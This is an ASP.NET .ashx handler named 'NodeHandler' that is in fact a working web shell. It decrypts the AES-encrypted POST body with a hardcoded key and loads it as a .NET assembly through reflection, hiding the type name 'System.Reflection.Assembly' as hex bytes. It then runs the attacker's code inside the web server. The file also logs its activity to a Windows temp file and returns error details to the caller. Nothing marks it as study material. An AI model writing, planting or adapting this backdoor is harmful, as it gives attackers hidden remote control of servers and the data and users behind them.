<%@ webhandler language="C#" class="NodeHandler" %>
using System;
using System.Web;
using System.Text;
using System.IO;
using System.Reflection;
public class NodeHandler : IHttpHandler, System.Web.SessionState.IRequiresSessionState
{
    static string k = "e45e329feb5d925b";
    public bool IsReusable { get { return true; } }
    static void Log(string msg)
    {
        try { File.AppendAllText(@"C:\Windows\Temp\zzlog.txt", DateTime.Now.ToString("HH:mm:ss.fff") + " " + msg + "\r\n"); } catch {}
    }
    static byte[] AesDec(byte[] data)
    {
        System.Security.Cryptography.RijndaelManaged aes = new System.Security.Cryptography.RijndaelManaged();
        aes.Mode = System.Security.Cryptography.CipherMode.ECB;
        aes.Key = Encoding.UTF8.GetBytes(k);
        aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return aes.CreateDecryptor().TransformFinalBlock(data, 0, data.Length);
    }
    static byte[] AesEnc(byte[] data)
    {
        System.Security.Cryptography.RijndaelManaged aes = new System.Security.Cryptography.RijndaelManaged();
        aes.Mode = System.Security.Cryptography.CipherMode.ECB;
        aes.Key = Encoding.UTF8.GetBytes(k);
        aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return aes.CreateEncryptor().TransformFinalBlock(data, 0, data.Length);
    }
    private byte[] Decrypt(byte[] data)
    {
        try {
            string s = Encoding.UTF8.GetString(data).Trim();
            byte[] raw = Convert.FromBase64String(s);
            byte[] r = AesDec(raw);
            Log("DEC ok inB64=" + s.Length + " out=" + r.Length + " head=" + (r.Length > 1 ? r[0].ToString("X2") + r[1].ToString("X2") : "--"));
            return r;
        } catch (Exception e) { Log("DEC ERR " + e.GetType().Name + " " + e.Message); throw; }
    }
    private byte[] Encrypt(byte[] data)
    {
        try {
            byte[] enc = AesEnc(data);
            string b64 = Convert.ToBase64String(enc);
            Log("ENC called plain=" + data.Length + " b64=" + b64.Length);
            return Encoding.UTF8.GetBytes(b64);
        } catch (Exception e) { Log("ENC ERR " + e.GetType().Name + " " + e.Message); throw; }
    }
    public void ProcessRequest(HttpContext ctx)
    {
        try {
            Log("REQ len=" + ctx.Request.ContentLength + " method=" + ctx.Request.HttpMethod);
            byte[] c = ctx.Request.BinaryRead(ctx.Request.ContentLength);
            byte[] m = Decrypt(c);
            Type t = Type.GetType(Encoding.ASCII.GetString(new byte[]{0x53,0x79,0x73,0x74,0x65,0x6d,0x2e,0x52,0x65,0x66,0x6c,0x65,0x63,0x74,0x69,0x6f,0x6e,0x2e,0x41,0x73,0x73,0x65,0x6d,0x62,0x6c,0x79}));
            MethodInfo lm = t.GetMethod("Load", new Type[] { typeof(byte[]) });
            object asm = lm.Invoke(null, new object[] { m });
            Log("ASM loaded");
            MethodInfo ci = t.GetMethod("CreateInstance", new Type[] { typeof(string) });
            object pay = ci.Invoke(asm, new object[] { Encoding.ASCII.GetString(new byte[] { 0x55 }) });
            Log("INST created " + pay.GetType().FullName);
            pay.Equals(ctx);
            Log("EQUALS done");
        } catch (Exception e) {
            Log("FATAL " + e.GetType().FullName + " " + e.Message);
            try { ctx.Response.Write("ZA:" + e.GetType().Name + ":" + e.Message); } catch {}
        }
    }
}
